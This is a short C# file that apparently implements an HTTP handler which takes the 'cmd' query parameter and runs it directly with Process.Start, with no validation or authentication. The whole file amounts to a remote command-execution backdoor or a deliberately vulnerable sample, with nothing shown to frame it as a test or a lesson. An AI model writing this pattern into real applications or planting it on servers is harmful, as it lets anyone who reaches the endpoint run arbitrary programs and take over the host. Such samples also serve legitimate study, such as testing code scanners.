using System.Diagnostics;

public class Handler {
    public void Run(HttpRequest Request) {
        string cmd = Request.Query["cmd"];
        Process.Start(cmd);
    }
}
